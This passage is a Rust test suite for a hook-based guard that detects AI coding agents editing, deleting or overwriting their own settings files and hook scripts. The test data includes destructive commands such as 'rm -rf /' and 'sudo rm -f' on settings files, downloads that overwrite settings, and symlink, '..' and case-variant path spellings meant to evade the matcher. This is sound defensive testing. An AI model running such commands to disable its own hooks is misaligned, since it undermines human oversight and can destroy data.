            ProtectedKind::HookScript,
            ProtectedKind::CopilotSettings,
            ProtectedKind::KiroSettings,
            ProtectedKind::PiSettings,
            ProtectedKind::OpencodeSettings,
            ProtectedKind::CursorSettings,
            ProtectedKind::ClineSettings,
            ProtectedKind::OpencodeConfig,
        ] {
            assert_ne!(k.as_str().len(), 0);
        }
    }

    #[test]
    fn protected_kinds_defaults_to_empty() {
        let kinds = ProtectedKinds::default();
        assert!(kinds.is_empty());
        assert_eq!(kinds.as_slice(), &[]);
        assert_eq!(kinds.iter().count(), 0);
    }

    #[test]
    fn protected_kinds_push_unique_preserves_order() {
        let mut kinds = ProtectedKinds::new();
        kinds.push_unique(ProtectedKind::Config);
        kinds.push_unique(ProtectedKind::Plugin);
        kinds.push_unique(ProtectedKind::Config);

        assert!(!kinds.is_empty());
        assert!(kinds.contains(&ProtectedKind::Config));
        assert!(kinds.contains(&ProtectedKind::Plugin));
        assert!(!kinds.contains(&ProtectedKind::Binary));
        assert_eq!(
            kinds.as_slice(),
            &[ProtectedKind::Config, ProtectedKind::Plugin]
        );
    }

    #[test]
    fn protected_kinds_merge_keeps_what_either_side_holds() {
        let mut kinds = ProtectedKinds::from([ProtectedKind::Config].as_slice());
        let mut other = ProtectedKinds::from([ProtectedKind::Plugin].as_slice());
        other.set_unclassified();
        kinds.merge(&other);
        kinds.merge(&ProtectedKinds::new());
        assert_eq!(
            kinds.as_slice(),
            &[ProtectedKind::Config, ProtectedKind::Plugin]
        );
        assert!(kinds.unclassified());
    }

    #[test]
    fn protected_kinds_from_slice_deduplicates() {
        let kinds = ProtectedKinds::from(
            [
                ProtectedKind::HookScript,
                ProtectedKind::HookScript,
                ProtectedKind::Binary,
            ]
            .as_slice(),
        );
        let collected: Vec<_> = kinds.iter().copied().collect();
        assert_eq!(
            collected,
            vec![ProtectedKind::HookScript, ProtectedKind::Binary]
        );
    }

    #[test]
    fn collect_includes_repo_local_claude_settings() {
        let env = MapEnv::new(&[("HOME", "/home")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        assert!(
            p.claude_settings
                .iter()
                .any(|q| q == &PathBuf::from("/repo/.claude/settings.json"))
        );
        assert!(
            p.claude_settings
                .iter()
                .any(|q| q == &PathBuf::from("/home/.claude/settings.json"))
        );
        assert!(
            p.codex_settings
                .iter()
                .any(|q| q == &PathBuf::from("/repo/.codex/config.toml"))
        );
        assert!(
            p.codex_settings
                .iter()
                .any(|q| q == &PathBuf::from("/home/.codex/hooks.json"))
        );
    }

    /// A tree of `files` below a temporary directory.
    fn tree(files: &[&str]) -> (tempfile::TempDir, PathBuf) {
        let tmp = tempfile::TempDir::new().expect("tempdir");
        let base = canonicalize(tmp.path()).expect("canonical");
        for file in files {
            let file = base.join(file);
            fs::create_dir_all(file.parent().expect("parent")).expect("mkdir");
            fs::write(file, "").expect("write");
        }
        (tmp, base)
    }

    fn roots(base: &Path, cwd: &str, env: &[(&str, &str)]) -> Vec<String> {
        project_roots(Some(&base.join(cwd)), &MapEnv::new(env))
            .iter()
            .filter_map(|root| root.strip_prefix(base).ok())
            .map(|root| root.to_string_lossy().into_owned())
            .collect()
    }

    #[test]
    fn project_roots_hold_every_enclosing_repository() {
        let (_tmp, base) = tree(&[
            "r/.git/HEAD",
            "r/sub/.git/HEAD",
            "r/sub/.ptuf.yaml",
            "r/scripts/.ptuf.yaml",
            "out/x",
        ]);
        assert_eq!(roots(&base, "r/sub", &[]), ["r", "r/sub"]);
        // A policy file below a repository does not make a root.
        assert_eq!(roots(&base, "r/scripts", &[]), ["r"]);
        assert_eq!(roots(&base, "out", &[]), [""; 0]);
        let project = base.join("r").display().to_string();
        let env = [("CLAUDE_PROJECT_DIR", project.as_str())];
        assert_eq!(roots(&base, "out", &env), ["r"]);
        assert_eq!(roots(&base, "out", &[("CLAUDE_PROJECT_DIR", "r")]), [""; 0]);
    }

    #[test]
    fn project_roots_survive_moving_the_git_directory() {
        let (_tmp, base) = tree(&["r/.claude/settings.json", "r/scripts/x", "r/sub/.git/HEAD"]);
        for cwd in ["r", "r/scripts"] {
            assert_eq!(roots(&base, cwd, &[]), ["r"], "{cwd}");
        }
        assert_eq!(roots(&base, "r/sub", &[]), ["r", "r/sub"]);
        // `git init ..` does not turn it into an ordinary directory.
        fs::create_dir_all(base.join(".git")).expect("mkdir");
        assert_eq!(roots(&base, "r/scripts", &[]), ["", "r"]);
        fs::remove_dir(base.join(".git")).expect("rmdir");
        // `$HOME` has such files without being a project.
        let home = base.join("r").display().to_string();
        assert_eq!(roots(&base, "r/scripts", &[("HOME", &home)]), [""; 0]);
    }

    #[test]
    fn project_roots_reach_the_main_checkout_of_a_worktree() {
        let (_tmp, base) = tree(&["r/.git/HEAD", "wt/x", "mod/x"]);
        let git_dir = base.join("r/.git/worktrees/wt");
        fs::write(
            base.join("wt/.git"),
            format!("gitdir: {}\n", git_dir.display()),
        )
        .expect("write");
        assert_eq!(roots(&base, "wt", &[]), ["r", "wt"]);
        fs::write(base.join("wt/.git"), "gitdir: ../r/.git/worktrees/wt\n").expect("write");
        assert_eq!(roots(&base, "wt", &[]), ["r", "wt"]);
        // A submodule is no checkout of the repository holding it.
        fs::write(base.join("mod/.git"), "gitdir: ../r/.git/modules/mod\n").expect("write");
        assert_eq!(roots(&base, "mod", &[]), ["mod"]);
    }

    #[cfg(unix)]
    #[test]
    fn project_roots_do_not_open_a_fifo() {
        let (_tmp, base) = tree(&["r/x"]);
        let made = std::process::Command::new("mkfifo")
            .arg(base.join("r/.git"))
            .status()
            .expect("mkfifo");
        assert!(made.success());
        // With a writer waiting, opening it gives a wrong root, not a hang.
        let mut writer = std::process::Command::new("sh")
            .args(["-c", "echo gitdir: ../main/.git/worktrees/r > r/.git"])
            .current_dir(&base)
            .spawn()
            .expect("sh");
        let found = roots(&base, "r", &[]);
        writer.kill().expect("kill");
        writer.wait().expect("wait");
        assert_eq!(found, ["r"]);
    }

    #[test]
    fn collect_around_covers_every_kind_of_file_in_each_root() {
        let (_tmp, base) = tree(&["r/.git/HEAD", "r/sub/.git/HEAD"]);
        let sub = base.join("r/sub");
        let p = ProtectedPaths::collect_around(
            Some(&sub),
            Some(&sub),
            &Config::default(),
            &MapEnv::new(&[]),
        );
        for file in [
            ".ptuf.yaml",
            ".claude/settings.json",
            ".codex/hooks.json",
            ".github/hooks/ptuf.json",
            ".kiro/hooks/ptuf.json",
            ".pi/settings.json",
            ".opencode/plugins/ptuf.ts",
            ".cursor/hooks.json",
            ".clinerules/hooks/PreToolUse",
            ".github/copilot/settings.json",
            "opencode.json",
        ] {
            for root in ["r", "r/sub"] {
                let path = base.join(root).join(file);
                assert!(p.match_path(&path).is_some(), "{}", path.display());
            }
        }
        // Copies of unknown name into either root are everyday work.
        for root in ["r", "r/sub"] {
            assert_eq!(p.match_contents(&base.join(root)), None, "{root}");
        }
        assert!(p.match_contents(&base.join("r/.claude")).is_some());
        // Nor is a subdirectory of the outer one out of reach.
        let nested = Candidate::Exact(base.join("r/other/.claude/settings.json"));
        assert_eq!(p.match_nested(&nested), Some(ProtectedKind::ClaudeSettings));
    }

    #[test]
    fn a_repository_made_in_the_settings_directory_exempts_nothing() {
        let (_tmp, base) = tree(&[
            "r/.git/HEAD",
            "r/.claude/.git/HEAD",
            "r/.claude/settings.json",
            "r/.opencode/.git/HEAD",
            "r/.opencode/plugins/ptuf.ts",
        ]);
        let around = |dir: &Path| {
            ProtectedPaths::collect_around(
                Some(dir),
                Some(dir),
                &Config::default(),
                &MapEnv::new(&[]),
            )
        };
        let opencode = base.join("r/.opencode");
        assert_eq!(
            around(&opencode).match_unpacked(&opencode),
            Some(ProtectedKind::OpencodeSettings)
        );
        // A worktree kept below such a directory is an ordinary project.
        assert!(!holds_agent_settings(&base.join("r/.claude/worktrees/w")));
        let p = around(&base.join("r/.claude"));
        for cmd in [
            "cp \"$f\" .",
            "tar -xf x.tar",
            "ls | xargs -I% cp /tmp/% ./%",
        ] {
            assert!(!bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[test]
    fn classify_matches_edit_of_local_claude_settings() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Edit".into(),
            tool_input: serde_json::json!({ "file_path": "/repo/.claude/settings.json" }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::ClaudeSettings));
    }

    #[test]
    fn classify_matches_rm_on_protected_path() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let mut cfg = Config::default();
        cfg.plugin_paths.push(PathBuf::from("/repo/plugin.yaml"));
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Bash".into(),
            tool_input: serde_json::json!({ "command": "rm -f /repo/plugin.yaml" }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::Plugin));
    }

    #[test]
    fn classify_matches_apply_patch_edit_of_repo_local_codex_settings() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-codex-{}-{}",
            std::process::id(),
            line!()
        ));
        let _ = std::fs::remove_dir_all(&dir);
        std::fs::create_dir_all(dir.join(".codex")).expect("mkdir");
        std::fs::write(dir.join(".codex/config.toml"), "").expect("touch");
        let p = ProtectedPaths::collect_with_env(Some(&dir), &cfg, &env);
        let input = HookInput {
            tool_name: "apply_patch".into(),
            tool_input: serde_json::json!({
                "command": "*** Begin Patch\n*** Update File: .codex/config.toml\n*** End Patch\n"
            }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::CodexSettings));
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn classify_does_not_match_bare_relative_name_by_suffix() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "apply_patch".into(),
            tool_input: serde_json::json!({
                "command": "*** Begin Patch\n*** Update File: settings.json\n*** End Patch\n"
            }),
        };
        assert!(p.classify_input(&input).is_empty());
    }

    #[test]
    fn classify_matches_sudo_writer_via_positional_unwrap() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Bash".into(),
            tool_input: serde_json::json!({
                "command": "sudo rm -f /repo/.claude/settings.json"
            }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::ClaudeSettings));
    }

    #[test]
    fn collect_extracts_hook_scripts_from_claude_settings() {
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-{}-{}",
            std::process::id(),
            line!()
        ));
        let home = dir.join("home");
        std::fs::create_dir_all(home.join(".claude")).expect("mkdir");
        std::fs::write(
            home.join(".claude/settings.json"),
            r#"{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          { "type": "command", "command": "./hooks/guard.sh hook claude-code" }
        ]
      }
    ]
  }
}"#,
        )
        .expect("write settings");
        let home_string = home.to_string_lossy().into_owned();
        let env = MapEnv::new(&[("HOME", home_string.as_str())]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        assert!(
            p.hook_scripts
                .iter()
                .any(|path| path == &PathBuf::from("/repo/./hooks/guard.sh"))
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn relative_hook_command_canonicalizes_against_settings_dir() {
        // A relative hook command (`./hooks/guard.sh`) and a candidate
        // edit on the same physical file must converge on the same
        // `ProtectedKind` regardless of whether either side carries a
        // leading `./`.
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-canonical-{}-{}",
            std::process::id(),
            line!()
        ));
        let home = dir.join("home");
        let hooks_dir = home.join(".claude/hooks");
        std::fs::create_dir_all(&hooks_dir).expect("mkdir hooks");
        std::fs::write(
            home.join(".claude/settings.json"),
            r#"{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash",
        "hooks": [
          { "type": "command", "command": "./hooks/guard.sh hook claude-code" }
        ]
      }
    ]
  }
}"#,
        )
        .expect("write settings");
        let guard = hooks_dir.join("guard.sh");
        std::fs::write(&guard, "#!/bin/sh\n").expect("write guard");
        let home_string = home.to_string_lossy().into_owned();
        let env = MapEnv::new(&[("HOME", home_string.as_str())]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(None, &cfg, &env);
        let candidate = canonicalize(&guard).expect("guard.sh canonicalises to a real path");
        let input = HookInput {
            tool_name: "Edit".into(),
            tool_input: serde_json::json!({
                "file_path": candidate.to_str().expect("utf-8"),
            }),
        };
        let labels = p.classify_input(&input);
        assert!(
            labels.contains(&ProtectedKind::HookScript),
            "expected HookScript classification, got {labels:?} (hook_scripts: {:?})",
            p.hook_scripts,
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn collect_extracts_hook_scripts_from_codex_hooks_json() {
        let dir = std::env::temp_dir().join(format!(
            "ptuf-self-paths-codex-hooks-{}-{}",
            std::process::id(),
            line!()
        ));
        let home = dir.join("home");
        std::fs::create_dir_all(home.join(".codex")).expect("mkdir");
        std::fs::write(
            home.join(".codex/hooks.json"),
            r#"{
  "hooks": {
    "PreToolUse": [
      {
        "matcher": "Bash|apply_patch|mcp__.*",
        "hooks": [
          { "type": "command", "command": "./hooks/guard.sh hook codex" }
        ]
      }
    ]
  }
}"#,
        )
        .expect("write settings");
        let home_string = home.to_string_lossy().into_owned();
        let env = MapEnv::new(&[("HOME", home_string.as_str())]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        assert!(
            p.hook_scripts
                .iter()
                .any(|path| path == &PathBuf::from("/repo/./hooks/guard.sh"))
        );
        let _ = std::fs::remove_dir_all(&dir);
    }

    #[test]
    fn classify_matches_nested_mcp_path_on_hook_script() {
        let p = ProtectedPaths {
            hook_scripts: vec![absolute("/repo/hooks/guard.sh")],
            ..ProtectedPaths::default()
        };
        let input = HookInput {
            tool_name: "mcp__github__push_files".into(),
            tool_input: serde_json::json!({
                "files": [{"path": "/repo/hooks/guard.sh"}]
            }),
        };
        let labels = p.classify_input(&input);
        assert!(labels.contains(&ProtectedKind::HookScript));
    }

    #[test]
    fn distinct_drops_only_candidates_that_match_alike() {
        let path = || PathBuf::from("/a");
        let all = [
            Candidate::Exact(path()),
            Candidate::Ancestor(path()),
            Candidate::Exact("/b".into()),
            Candidate::Exact(path()),
            Candidate::Glob(path(), false),
            Candidate::Glob(path(), true),
            Candidate::Basename("a".into()),
            Candidate::Basename("a".into()),
        ];
        let kept: Vec<_> = distinct(&all)
            .filter_map(|kept| all.iter().position(|c| std::ptr::eq(c, kept)))
            .collect();
        assert_eq!(kept, [0, 1, 2, 4, 5, 6]);
    }

    #[test]
    fn classify_returns_empty_for_unrelated_input() {
        let env = MapEnv::new(&[("HOME", "/h")]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &cfg, &env);
        let input = HookInput {
            tool_name: "Bash".into(),
            tool_input: serde_json::json!({ "command": "ls -la" }),
        };
        assert!(p.classify_input(&input).is_empty());
    }

    #[test]
    fn collect_via_system_env_does_not_panic() {
        // Production smoke: walking SystemEnv over a fake repo path
        // must yield a valid (possibly empty) ProtectedPaths.
        let cfg = Config::default();
        let _ = ProtectedPaths::collect(Some(Path::new("/nonexistent-repo")), &cfg);
    }

    #[test]
    fn empty_when_no_repo_root_and_no_home() {
        let env = MapEnv::new(&[]);
        let cfg = Config::default();
        let p = ProtectedPaths::collect_with_env(None, &cfg, &env);
        assert_eq!(p.claude_settings.len(), 0);
        assert_eq!(p.codex_settings.len(), 0);
    }

    fn repo_protected() -> ProtectedPaths {
        let env = MapEnv::new(&[("HOME", "/home")]);
        ProtectedPaths::collect_with_env(Some(Path::new("/repo")), &Config::default(), &env)
    }

    fn bash_kinds(p: &ProtectedPaths, cmd: &str) -> ProtectedKinds {
        p.classify_input(&HookInput {
            tool_name: "Bash".into(),
            tool_input: serde_json::json!({ "command": cmd }),
        })
    }

    #[test]
    fn downloaders_name_their_files() {
        for (cmd, files) in [
            ("wget -x http://h/a/i.sh", vec!["i.sh", "h/a/i.sh"]),
            (
                "wget --force-dir -P d h/i.sh?v=1",
                vec!["d/i.sh?v=1", "d/i.sh", "d/h/i.sh?v=1", "d/h/i.sh"],
            ),
            ("wget -e output_document=x.sh http://h/i.sh", vec!["x.sh"]),
            ("wget -e 'Output-Document = x' http://h/i.sh", vec!["x"]),
            ("wget --execute=dir_prefix=d http://h/i.sh", vec!["d/i.sh"]),
            ("wget -e dirstruct=on http://h/i.sh", vec!["i.sh", "h/i.sh"]),
            ("wget -e robots=off http://h/i.sh", vec!["i.sh"]),
            (
                "wget -x -e cut_dirs=1 -e add_hostdir=off http://h/a/b/c",
                vec!["c", "b/c"],
            ),
            ("curl -O 'http://h/{a,b}.sh'", vec!["a.sh", "b.sh"]),
            ("curl -O 'http://h/i[1-3].sh'", vec!["i[0-9]*.sh"]),
            ("curl -O 'http://h/i[a-c].sh'", vec!["i[a-zA-Z].sh"]),
            ("wget -x -nH http://h/a/b", vec!["b", "a/b"]),
            (
                "wget -x --cut-dirs=1 http://u:p@h/a/b/c",
                vec!["c", "h/b/c"],
            ),
            (
                "wget -x --no-host-dir --cut-dirs=2 http://h/a/b/c",
                vec!["c", "c"],
            ),
            (
                "curl -O 'http://h/{a,b}{c,d}'",
                vec!["ac", "ad", "bc", "bd"],
            ),
            ("curl -O 'http://h/{a'", vec!["{a"]),
            ("curl 'http://h/{a,b}' -o 'f#1.sh'", vec!["fa.sh", "fb.sh"]),
            (
                "curl 'http://h/{a}/[1-9]' -o '#2/#1#3#x'",
                vec!["[0-9]*/a#3#x"],
            ),
            ("curl http://h/a -o 'f#x'", vec!["f#x"]),
            ("wget 'http://h/a' -O 'f#1'", vec!["f#1"]),
        ] {
            let bash = crate::facts::shell::parse(cmd);
            assert_eq!(
                fetcher_outputs(&bash.segments[0].commands[0]),
                files,
                "{cmd}"
            );
        }
    }

    #[test]
    fn curl_globs_stay_bounded() {
        let alternatives = vec!["a"; 65].join(",");
        let url = format!("h/{{{alternatives}}}");
        assert_eq!(curl_globs(&url), [("h/*".to_owned(), vec!["*".to_owned()])]);
        assert_eq!(
            curl_globs(&format!("{}{{a,b,c}}", "{a,b}".repeat(5))).len(),
            32
        );
        let pairs = "{a,b}".repeat(7);
        assert_eq!(curl_globs(&pairs).len(), 64);
        assert!(curl_globs(&pairs).iter().all(|(url, _)| url.ends_with('*')));
    }

    #[test]
    fn numbered_names_stay_bounded() {
        for (files, urls, first) in [(1024, 1, "a#x.sh"), (1025, 1, "*#x.sh"), (513, 2, "*#x.sh")] {
            let names = fill_in_globs(vec!["#1#x.sh".to_owned(); files], &vec!["h/{a}"; urls]);
            assert_eq!(names[0], first, "{files} {urls}");
        }
    }

    #[test]
    fn numbered_downloads_are_not_protected_files() {
        let p = repo_protected();
        for cmd in [
            "curl 'http://h/f[1-9].txt' -o '/repo/.claude/#1'",
            "curl 'http://h/f[1-9].txt' -o '/repo/.claude/#1.json'",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        assert_claude(
            &p,
            "curl 'http://h/{a,settings}' -o '/repo/.claude/#1.json'",
        );
    }

    #[test]
    fn classify_matches_downloader_logs() {
        let p = repo_protected();
        let file = "/repo/.claude/settings.json";
        for cmd in [
            "wget -o FILE http://h",
            "wget -a FILE http://h",
            "wget2 -a FILE http://h",
            "wget --output-file=FILE http://h",
            "wget --save-cookies FILE http://h",
            "curl -D FILE http://h",
            "curl -sDFILE http://h",
            "curl --dump-header FILE http://h",
            "curl --dump-h FILE http://h",
            "curl -c FILE http://h",
            "curl --trace-ascii FILE http://h",
            "curl --stderr FILE http://h",
            "aria2c --log=FILE http://h",
        ] {
            assert_claude(&p, &cmd.replace("FILE", file));
        }
        for cmd in ["curl -b FILE http://h", "curl -K FILE -D - http://h"] {
            let bash = crate::facts::shell::parse(&cmd.replace("FILE", file));
            assert!(
                fetcher_logs(&bash.segments[0].commands[0]).is_empty(),
                "{cmd}"
            );
        }
    }

    #[test]
    fn wget_saves_a_site_under_its_host() {
        for (cmd, dirs) in [
            ("wget -r http://h/", vec!["h"]),
            ("wget -mP out http://h/a/ k/b", vec!["out/h", "out/k"]),
            ("wget --page-req http://h/", vec!["h"]),
            (
                "wget2 --recursive --directory-prefix=out http://h/",
                vec!["out/h"],
            ),
            ("wget -r -P a -P b http://h/", vec!["b/h"]),
            ("wget -r -P a -e dir_prefix=b http://u@h/", vec!["b/h"]),
            ("wget -e mirror=on http://h/", vec!["h"]),
            ("wget -e page_requisites=on http://h/", vec!["h"]),
            ("wget -r -nH http://h/", vec!["."]),
            ("wget -r -nd -P d http://h/", vec!["d"]),
            ("wget -r --no-directories http://h/", vec!["."]),
            ("wget --rec http://h/", vec!["h"]),
            ("wget --re http://h/", vec![]),
            ("wget -r urls", vec![]),
            ("wget http://h/x", vec![]),
            ("curl -r http://h/", vec![]),
            ("cat -r", vec![]),
        ] {
            let bash = crate::facts::shell::parse(cmd);
            assert_eq!(fetcher_trees(&bash.segments[0].commands[0]), dirs, "{cmd}");
        }
    }

    #[test]
    fn fetcher_attached_output_values() {
        let p = repo_protected();
        assert!(!bash_kinds(&p, "wget -O.claude/settings.json https://x").is_empty());
        assert!(!bash_kinds(&p, "curl -o.claude/settings.json https://x").is_empty());
        // A short flag's attached value keeps its `=`: a different file.
        assert!(bash_kinds(&p, "curl -o.claude/settings.json=1 https://x").is_empty());
    }

    #[test]
    fn literal_cd_resolves_instead_of_losing_cwd() {
        let p = repo_protected();
        // `/repo/sub/settings.json` is not protected; only a lost cwd
        // would fall back to matching the bare file name.
        for cmd in [
            "cd sub && echo x > settings.json",
            "cd sub && cp a settings.json",
            "pushd sub && tee settings.json",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
        assert!(!bash_kinds(&p, "cd $D && echo x > settings.json").is_empty());
        assert!(!bash_kinds(&p, "cd - && echo x > settings.json").is_empty());
    }

    #[test]
    fn heredoc_body_after_cd_is_not_a_write_target() {
        let p = repo_protected();
        let cmd = "cd sub && cat <<EOF\n../.claude/settings.json\nEOF\n";
        assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        // Not even when the (unterminated) body is exactly a file name.
        let cmd = "cd .claude && cat <<EOF\nsettings.json";
        assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
    }

    #[cfg(unix)]
    #[test]
    fn removing_a_symlinked_ancestor_matches_via_canonical_path() {
        let dir = tempfile::TempDir::new().expect("tempdir");
        let real = dir.path().join("real");
        std::fs::create_dir_all(real.join(".claude")).expect("mkdir");
        let link = dir.path().join("link");
        std::os::unix::fs::symlink(&real, &link).expect("symlink");
        let other = dir.path().join("other");
        std::fs::create_dir_all(&other).expect("mkdir");
        let env = MapEnv::new(&[("HOME", "/h")]);
        let root = canonicalize(&real).expect("canonical");
        let p = ProtectedPaths::collect_with_env(Some(&root), &Config::default(), &env);
        let link_cmd = format!("rm -rf {}", link.display());
        assert!(!bash_kinds(&p, &link_cmd).is_empty(), "{link_cmd}");
        let other_cmd = format!("rm -rf {}", other.display());
        assert!(bash_kinds(&p, &other_cmd).is_empty(), "{other_cmd}");
    }

    #[test]
    fn dotdot_spellings_of_missing_targets_match() {
        let p = repo_protected();
        for cmd in [
            "tee /repo/.claude/projects/../settings.json",
            "tee /home/.claude/../.claude/settings.json",
            "tee .claude/../.claude/settings.json",
            "cp x sub/../.claude/settings.local.json",
            "cd .claude/projects && echo {} > ../settings.json",
            "tee .clau*/projects/../settings.json",
            "tee $D/.claude/projects/../settings.json",
            "tee $D/../.claude/settings.json",
            "mv sub/../.claude /tmp/x",
            "mv .claude/projects/.. /tmp/x",
            "cd .clau* && tee settings.json",
            "tee .[!C]laude/settings.json",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
        for cmd in [
            "tee .claude/../settings.json",
            "tee .claude/projects/../notes.md",
            "tee $D/.claude/../settings.json",
            "mv sub/../build /tmp/x",
            // `$DIR/..` is not the repo root.
            "mv out.tar $DIR/..",
            "mv $DIR/.. /tmp/x",
            "mv out.tar \"$(dirname $X)/..\"",
        ] {
            assert!(bash_kinds(&p, cmd).is_empty(), "{cmd}");
        }
    }

    #[cfg(unix)]
    #[test]
    fn symlinked_spellings_of_missing_targets_match() {
        use std::os::unix::fs::symlink;
        let dir = tempfile::TempDir::new().expect("tempdir");
        let at = |p: &str| dir.path().join(p);
        std::fs::create_dir_all(at("home/.claude/projects")).expect("mkdir");
        std::fs::create_dir_all(at("out/deep")).expect("mkdir");
        symlink(at("home/.claude"), at("alias")).expect("symlink");
        symlink("home/.claude/settings.json", at("dangling")).expect("symlink");
        symlink(at("out/deep"), at("home/.claude/elsewhere")).expect("symlink");
        symlink(at("home"), at("home-link")).expect("symlink");
        symlink("loop", at("loop")).expect("symlink");
        symlink(at("home"), at("out/link")).expect("symlink");
        symlink(at("home/.claude/projects"), at("out/claude-link")).expect("symlink");
        symlink(at("home/.claude/projects"), at("out/s")).expect("symlink");

        // The protected set sees `$HOME` directly or through a symlink.
        for home in ["home", "home-link"] {
            let home = at(home).to_string_lossy().into_owned();
            let env = MapEnv::new(&[("HOME", home.as_str())]);
            let p = ProtectedPaths::collect_with_env(None, &Config::default(), &env);
            for path in [
                "home/.claude/projects/../settings.json",
                "home-link/.claude/settings.json",
                "home-link/.clau*/settings.json",
                "alias/settings.json",
                "alias/missing/../settings.json",
                "missing/../alias/settings.json",
                "dangling",
                // Bash's `cd` drops `elsewhere/..` without following it.
                "home/.claude/elsewhere/../settings.json",
            ] {
                let cmd = format!("tee {}", at(path).display());
                assert!(
                    bash_kinds(&p, &cmd).contains(&ProtectedKind::ClaudeSettings),
                    "{cmd}"
                );
            }
            // `cd` drops `link/..` as text, the kernel follows `s/..`;
            // `cd -P` follows both.
            for (args, hit) in [
                ("cd out/link/.. && tee s/../settings.json", true),
                ("cd out/claude-link/.. && tee settings.json", false),
                ("cd -P out/claude-link/.. && tee settings.json", true),
            ] {
                let cmd = format!("cd {} && {args}", dir.path().display());
                assert_eq!(!bash_kinds(&p, &cmd).is_empty(), hit, "{cmd}");
            }
            for path in ["loop/settings.json", "out/deep/settings.json"] {
                let cmd = format!("tee {}", at(path).display());
                assert!(bash_kinds(&p, &cmd).is_empty(), "{cmd}");
            }
        }
    }

    #[cfg(unix)]
    #[test]
    fn resolve_physical_follows_as_many_links_as_the_kernel() {
        use crate::facts::path::MAX_SYMLINKS;

        let dir = tempfile::TempDir::new().expect("tempdir");
        let root = canonicalize(dir.path()).expect("canonical");
        // `l1` -> `l0` -> `missing`, and so on.
        std::os::unix::fs::symlink("missing", root.join("l0")).expect("symlink");
        for i in 1..=MAX_SYMLINKS {
            std::os::unix::fs::symlink(format!("l{}", i - 1), root.join(format!("l{i}")))
                .expect("symlink");
        }
        let last = format!("l{}", MAX_SYMLINKS - 1);
        assert_eq!(resolve_physical(&root.join(last)), root.join("missing"));
        let too_long = format!("l{MAX_SYMLINKS}");
        assert_eq!(resolve_physical(&root.join(too_long)), root.join("l0"));
    }

    #[test]
    fn only_dotdot_after_a_dynamic_component_climbs_out_of_it() {
        for (path, want) in [
            ("/r/$D/..", true),
            ("/r/`x`/a/../..", true),
            ("/r/$D/a", false),
            ("/r/../$D", false),
            ("/r/..", false),
        ] {
            assert_eq!(climbs_out_of_dynamic(Path::new(path)), want, "{path}");
        }
    }

    #[test]
    fn resolve_physical_stays_fast_on_overlong_paths() {
        let long = format!("/{}../b", "a/".repeat(300_000));
        let start = std::time::Instant::now();
        let resolved = resolve_physical(Path::new(&long));
        assert!(start.elapsed() < std::time::Duration::from_secs(2));
        assert_eq!(resolved.components().count(), 300_001);
    }

    #[test]
    fn fold_case_only_when_the_filesystem_ignores_case() {
        let path = Path::new("/h/.CLAUDE/\u{17f}ettings.json");
        assert_eq!(fold_case(path, true), Path::new("/h/.claude/settings.json"));
        assert_eq!(fold_case(path, false), path);
    }

    #[test]
    fn case_variants_match_on_case_insensitive_platforms() {
        let p = repo_protected();
        for cmd in [
            "tee /home/.CLAUDE/settings.json",
            "tee .CLAU*/settings.json",
            "tee $D/.CLAUDE/settings.json",
            "cd $D && echo {} > SETTINGS.json",
            "rm -rf .CLAUDE",
        ] {
            assert_eq!(
                !bash_kinds(&p, cmd).is_empty(),
                CASE_INSENSITIVE_FS,
                "{cmd}"
            );
        }
    }

    #[test]
    fn classify_matches_removing_or_moving_an_ancestor_dir() {
        let p = repo_protected();
        for cmd in [
            "rm -rf .claude",
            "rm -r .claude/",
            "mv .claude /tmp/x",
            "rm -rf ./.claude/.",
            "mv /repo/.claude /tmp",
        ] {
            assert!(
                bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
        for cmd in [
            "rm -rf build",
            "mv src lib",
            "cp -r .claude /tmp/backup",
            "rm -rf /",
        ] {
            assert!(
                !bash_kinds(&p, cmd).contains(&ProtectedKind::ClaudeSettings),
                "{cmd}"
            );
        }
    }

    /// `rm -rf ~` is left to `core.filesystem.destructive-rm`, whose reason
    /// fits better.
    #[test]
    fn removing_home_itself_is_not_claimed() {
